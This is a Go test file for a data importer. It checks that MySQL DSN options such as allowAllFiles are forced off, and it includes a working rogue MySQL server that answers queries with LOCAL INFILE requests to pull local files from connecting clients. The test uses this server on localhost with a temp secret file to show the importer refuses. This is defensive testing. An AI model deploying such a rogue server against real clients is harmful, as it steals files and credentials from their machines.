package importer

import (
	"context"
	"database/sql"
	"io"
	"net"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
)

func TestSafeMySQLConfigForcesDangerousOptionsOff(t *testing.T) {
	cfg, err := safeMySQLConfig("u:p@tcp(10.0.0.1:3306)/db?allowAllFiles=true&allowCleartextPasswords=true&allowOldPasswords=true&multiStatements=true")
	if err != nil {
		t.Fatal(err)
	}
	if cfg.AllowAllFiles || cfg.AllowCleartextPasswords || cfg.AllowOldPasswords || cfg.MultiStatements {
		t.Fatalf("dangerous options survived: %+v", cfg)
	}
	if cfg.Addr != "10.0.0.1:3306" || cfg.DBName != "db" || cfg.User != "u" {
		t.Fatalf("connection details lost: %+v", cfg)
	}
	if strings.Contains(cfg.FormatDSN(), "allowAllFiles") {
		t.Fatalf("formatted DSN still allows all files: %s", cfg.FormatDSN())
	}
}

func TestSafeMySQLConfigRejectsMalformedDSN(t *testing.T) {
	if _, err := safeMySQLConfig("not a dsn?"); err == nil {
		t.Fatal("expected an error for a malformed DSN")
	}
}

// rogueMySQL is a minimal MySQL server that answers every query with a
// LOCAL INFILE request for target, the way a hostile import source would.
// It returns how many file bytes the client sent back.
func rogueMySQL(t *testing.T, target string) (addr string, received func() int) {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { ln.Close() })
	var mu sync.Mutex
	total := 0
	write := func(c net.Conn, seq byte, payload []byte) {
		hdr := []byte{byte(len(payload)), byte(len(payload) >> 8), byte(len(payload) >> 16), seq}
		_, _ = c.Write(append(hdr, payload...))
	}
	read := func(c net.Conn) ([]byte, byte, error) {
		hdr := make([]byte, 4)
		if _, err := io.ReadFull(c, hdr); err != nil {
			return nil, 0, err
		}
		n := int(hdr[0]) | int(hdr[1])<<8 | int(hdr[2])<<16
		body := make([]byte, n)
		_, err := io.ReadFull(c, body)
		return body, hdr[3], err
	}
	ok := []byte{0x00, 0x00, 0x00, 0x02, 0x00, 0x00, 0x00}
	go func() {
		for {
			c, err := ln.Accept()
			if err != nil {
				return
			}
			go func(c net.Conn) {
				defer c.Close()
				var caps uint32 = 0x0200 | 0x8000 | 0x80000 | 0x0080 | 0x0008 // protocol41, secure conn, plugin auth, local files, connect with db
				hs := []byte{10}
				hs = append(hs, "8.0.0-rogue\x00"...)
				hs = append(hs, 1, 0, 0, 0)
				hs = append(hs, "abcdefgh\x00"...)
				hs = append(hs, byte(caps), byte(caps>>8), 0x21, 0x02, 0x00, byte(caps>>16), byte(caps>>24), 21)
				hs = append(hs, make([]byte, 10)...)
				hs = append(hs, "ijklmnopqrst\x00"...)
				hs = append(hs, "mysql_native_password\x00"...)
				write(c, 0, hs)
				if _, seq, err := read(c); err != nil {
					return
				} else {
					write(c, seq+1, ok)
				}
				for {
					cmd, _, err := read(c)
					if err != nil || len(cmd) == 0 {
						return
					}
					switch cmd[0] {
					case 0x03: // COM_QUERY
						write(c, 1, append([]byte{0xfb}, target...))
						for {
							data, seq, err := read(c)
							if err != nil {
								return
							}
							if len(data) == 0 {
								write(c, seq+1, ok)
								break
							}
							mu.Lock()
							total += len(data)
							mu.Unlock()
						}
					case 0x01: // COM_QUIT
						return
					default:
						write(c, 1, ok)
					}
				}
			}(c)
		}
	}()
	return ln.Addr().String(), func() int {
		mu.Lock()
		defer mu.Unlock()
		return total
	}
}

func TestMySQLImportRefusesLocalInfileFromServer(t *testing.T) {
	secret := filepath.Join(t.TempDir(), "secret.txt")
	if err := os.WriteFile(secret, []byte("api_key = \"top-secret\"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	addr, received := rogueMySQL(t, secret)
	dsn := "attacker:pw@tcp(" + addr + ")/victim?allowAllFiles=true"

	// The rogue server works: a raw driver connection with allowAllFiles
	// hands it the file.
	raw, err := sql.Open("mysql", dsn)
	if err != nil {
		t.Fatal(err)
	}
	_, _ = raw.Exec("SELECT 1")
	raw.Close()
	if received() == 0 {
		t.Fatal("test server did not receive the file over a raw allowAllFiles connection")
	}
	before := received()

	src, err := NewMySQL(dsn, "", "SELECT 1", nil)
	if err != nil {
		t.Fatalf("NewMySQL: %v", err)
	}
	defer src.Close()
	recs, errs := src.Stream(context.Background())
	for range recs {
	}
	streamErr := <-errs
	if streamErr == nil || !strings.Contains(streamErr.Error(), "not registered") {
		t.Errorf("expected the driver to refuse the file, got %v", streamErr)
	}
	if got := received() - before; got != 0 {
		t.Fatalf("import sent %d bytes of a local file to the MySQL server", got)
	}
}
